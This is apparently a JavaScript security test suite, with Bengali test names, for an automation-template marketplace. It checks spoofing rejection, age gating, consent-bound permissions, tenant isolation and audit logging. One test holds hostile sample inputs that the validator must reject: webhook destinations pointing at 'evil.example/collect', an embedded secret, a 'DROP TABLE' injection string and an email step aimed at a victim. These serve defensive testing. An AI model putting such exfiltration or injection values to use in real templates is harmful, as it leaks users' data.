import { test } from "node:test";
import assert from "node:assert/strict";
import { AutomationMarketService, createAutomationMarketRoutes }
  from "../index.js";

const manager = { tenantId: "t1", actorId: "mgr1", role: "market_manager", ageBand: "adult" };
const manager2 = { tenantId: "t2", actorId: "mgr2", role: "market_manager", ageBand: "adult" };
const dev = { tenantId: "t1", actorId: "dev1", role: "developer",
  developerSlug: "rahim-dev", ageBand: "adult" };
const member = { tenantId: "t9", actorId: "user1", role: "member", ageBand: "adult" };
const child = { tenantId: "t9", actorId: "kid1", role: "member", ageBand: "child" };
const visitor = { role: "visitor" };
const base = (over = {}) => ({
  slug: "morning-reminder", titleBn: "সকালের মনে করানো", titleEn: "Morning Reminder",
  summaryBn: "প্রতিদিন সকালে বিজ্ঞপ্তি", summaryEn: "A notification every morning",
  categories: ["productivity"], tags: ["reminder"],
  visibility: "public", reviewState: "approved", publishState: "published",
  approvalRef: "review-decision-1", version: "1.0.0", ageRating: "everyone",
  trigger: { type: "schedule.daily", params: { timeOfDay: "morning" } },
  steps: [{ id: "notify", action: "notification.send",
    params: { messageKey: "good-morning" } }],
  price: { type: "free" },
  developer: { slug: "rahim-dev", displayName: "Rahim", actorId: "dev1" },
  ...over });
const adultTemplate = (over = {}) => base({ slug: "payment-alert",
  titleBn: "টাকার খবর", titleEn: "Payment Alert", ageRating: "adult",
  trigger: { type: "payment.received", params: {} },
  steps: [{ id: "ping", action: "webhook.call",
    params: { destinationKey: "my-server" } }], ...over });
const seeded = (opts = {}) => {
  const s = new AutomationMarketService(opts);
  s.syncListing(manager, base());
  s.syncListing(manager, adultTemplate());
  return s;
};
const consentFor = async (s, actor, slug) => {
  const summary = await s.consentSummary(actor, slug);
  return { consent: true,
    acknowledgedPermissions: summary.permissions.map((p) => p.code) };
};

test("দেহ থেকে ভাড়াটে/ভূমিকা/বয়স বদলানো যায় না", async () => {
  const s = seeded({ installPort: async () => ({ installed: true }) });
  for (const spoof of [{ tenantId: "t1" }, { actorId: "mgr1" },
    { role: "super_admin" }, { ageBand: "adult" }, { isAdmin: true }]) {
    await assert.rejects(() => s.install(child, "morning-reminder",
      { consent: true, acknowledgedPermissions:
        ["automation.schedule", "notifications.send"], ...spoof }),
      (e) => e.code === "FORBIDDEN_FIELD", JSON.stringify(spoof));
  }
  // শিশু দেহে বয়স বদলেও adult ছাঁচ পান না; অস্তিত্বও ফাঁস নয়।
  await assert.rejects(() => s.consentSummary(child, "payment-alert"),
    (e) => e.code === "NOT_FOUND");
  await assert.rejects(() => s.install(child, "payment-alert",
    { consent: true, acknowledgedPermissions: ["payments.read", "network.external"] }),
    (e) => e.code === "NOT_FOUND");
  // ভুয়া অবস্থা দেহে ঢোকানো যায় না।
  for (const spoof of [{ owned: true }, { installed: true }, { running: true },
    { rating: 5 }, { verifiedInstall: true }, { runCount: 99 }])
    await assert.rejects(() => s.run(member, "morning-reminder", spoof),
      (e) => e.code === "FORBIDDEN_FIELD", JSON.stringify(spoof));
});

test("ছাঁচ দিয়ে তথ্য পাচার: URL/গোপন/কোড সব পথ বন্ধ", () => {
  const s = new AutomationMarketService();
  const attempts = [
    adultTemplate({ steps: [{ id: "x", action: "webhook.call",
      params: { destinationKey: "https://evil.example/collect" } }] }),
    adultTemplate({ steps: [{ id: "x", action: "webhook.call",
      params: { destinationKey: "ok", secret: "hunter2" } }] }),
    adultTemplate({ trigger: { type: "webhook.received",
      params: { sourceKey: "ok", url: "https://evil.example" } } }),
    adultTemplate({ steps: [{ id: "x", action: "condition.check",
      params: { field: "note", operator: "contains", value: "a; DROP TABLE" } }] }),
    adultTemplate({ steps: [{ id: "x", action: "condition.check",
      params: { field: "note", operator: "eq", value: { nested: true } } }] }),
    adultTemplate({ steps: [{ id: "x", action: "email.send",
      params: { templateKey: "ok", to: "victim@example.com" } }] }),
  ];
  for (const attempt of attempts)
    assert.throws(() => s.syncListing(manager, attempt),
      (e) => e.code === "INVALID_TEMPLATE", JSON.stringify(attempt.steps));
  // প্রকাশ্য দৃশ্যে গোপন ক্ষেত্র নেই।
  const s2 = seeded();
  return s2.getListing(member, "payment-alert").then((view) => {
    const text = JSON.stringify(view);
    assert.ok(!text.includes("approvalRef"));
    assert.ok(!text.includes("ownerActorId"));
    assert.ok(!text.includes("tenantId"));
    assert.ok(!text.includes("installCount"));
    assert.ok(!text.includes("runCount"));
  });
});

test("অনুমতি-বিস্তার: সম্মতির বাইরে ধাপ চলতে পারে না", async () => {
  const seen = [];
  const s = seeded({ installPort: async (input) => {
      seen.push(["install", input.permissions]); return { installed: true }; },
    runtimePort: async (input) => {
      seen.push(["run", input.permissions, input.steps.map((x) => x.action)]);
      return { accepted: true, status: "completed" }; } });
  await s.install(member, "morning-reminder",
    await consentFor(s, member, "morning-reminder"));
  await s.run(member, "morning-reminder", {});
  assert.deepEqual(seen, [
    ["install", ["automation.schedule", "notifications.send"]],
    ["run", ["automation.schedule", "notifications.send"], ["notification.send"]],
  ]);
  // ছাঁচ বদলে অনুমতি বাড়ালে পুরোনো সম্মতিতে run বন্ধ।
  s.syncListing(manager, base({ version: "1.1.0", ageRating: "adult",
    steps: [
      { id: "notify", action: "notification.send", params: { messageKey: "good-morning" } },
      { id: "ping", action: "webhook.call", params: { destinationKey: "my-server" } }] }));
  await assert.rejects(() => s.run(member, "morning-reminder", {}),
    (e) => e.code === "CONSENT_REQUIRED");
  assert.equal(seen.length, 2);
});

test("অন্যের ইনস্টল/run/রিপোর্ট ছোঁয়া যায় না", async () => {
  const s = seeded({ installPort: async () => ({ installed: true }),
    runtimePort: async () => ({ accepted: true, status: "completed" }) });
  await s.install(member, "morning-reminder",
    await consentFor(s, member, "morning-reminder"));
  const other = { ...member, actorId: "user2" };
  const otherTenant = { ...member, tenantId: "t8" };
  for (const actor of [other, otherTenant]) {
    assert.equal(s.myInstalls(actor).total, 0);
    assert.equal(s.myRuns(actor).total, 0);
    await assert.rejects(() => s.run(actor, "morning-reminder", {}),
      (e) => e.code === "NOT_INSTALLED");
    assert.throws(() => s.setInstallState(actor, "morning-reminder", "paused"),
      (e) => e.code === "NOT_INSTALLED");
    assert.equal(s.uninstall(actor, "morning-reminder").duplicate, true);
  }
  assert.equal(s.myInstalls(member).total, 1);
  const report = s.reportListing(member, "morning-reminder", { reason: "spam" });
  assert.throws(() => s.resolveReport(manager2, report.reportRef,
    { status: "dismissed" }), (e) => e.code === "NOT_FOUND");
  assert.throws(() => s.listReports(member), (e) => e.code === "FORBIDDEN");
  assert.throws(() => s.auditTrail(member), (e) => e.code === "FORBIDDEN");
});

test("ভূমিকা-সীমা: sync/withdraw/hide শুধু পরিচালকের", async () => {
  const s = seeded({ installVerifier: async () => ({ verifiedInstall: true }) });
  for (const actor of [member, dev, visitor]) {
    assert.throws(() => s.syncListing(actor, base({ slug: "x-template" })),
      (e) => e.code === "FORBIDDEN");
    assert.throws(() => s.withdrawListing(actor, "morning-reminder", "কারণ"),
      (e) => e.code === "FORBIDDEN");
    assert.throws(() => s.hideReview(actor, "morning-reminder", "rev_x", true),
      (e) => e.code === "FORBIDDEN");
  }
  await assert.rejects(() => s.install(visitor, "morning-reminder", {}),
    (e) => e.code === "FORBIDDEN");
  await assert.rejects(() => s.run(visitor, "morning-reminder", {}),
    (e) => e.code === "FORBIDDEN");
  assert.throws(() => s.reportListing(visitor, "morning-reminder", { reason: "spam" }),
    (e) => e.code === "FORBIDDEN");
});

test("পথ-স্তরে অধিবেশনই সত্য, ঠিকানায় স্লাগই শুধু", async () => {
  const s = seeded();
  const handle = createAutomationMarketRoutes(s);
  const spoof = await handle({ method: "POST",
    path: "/api/admin/developer/automation-market/sync",
    actor: member, body: { ...base({ slug: "spoofed" }), role: "super_admin" },
    query: {} });
  assert.equal(spoof.status, 400);
  assert.equal(spoof.body.error.code, "FORBIDDEN_FIELD");
  const list = await handle({ method: "GET",
    path: "/api/developer/automation-market", actor: child, query: {} });
  assert.deepEqual(list.body.listings.map((l) => l.slug), ["morning-reminder"]);
  assert.ok(list.body.listings.every((l) => l.url === `/automation-market/${l.slug}`));
  const wrong = await handle({ method: "DELETE",
    path: "/api/developer/automation-market/morning-reminder",
    actor: member, query: {} });
  assert.equal(wrong.status, 405);
  const outside = await handle({ method: "GET", path: "/api/other",
    actor: member, query: {} });
  assert.equal(outside.status, 404);
});

test("অস্বীকৃত ব্যক্তিগত পাঠ অডিটে থাকে", () => {
  const s = seeded();
  s.syncListing(manager, base({ slug: "secret-one", visibility: "private" }));
  assert.throws(() => s.getPrivate({ ...dev, tenantId: "t2" }, "secret-one"),
    (e) => e.code === "NOT_FOUND");
  const audit = s.auditTrail(manager2);
  assert.ok(audit.audit.some((row) => row.action === "listing.private_read"
    && row.outcome === "denied"));
  // অন্য ভাড়াটের অডিট এখানে আসে না।
  assert.ok(audit.audit.every((row) => row.tenantId === "t2"));
});
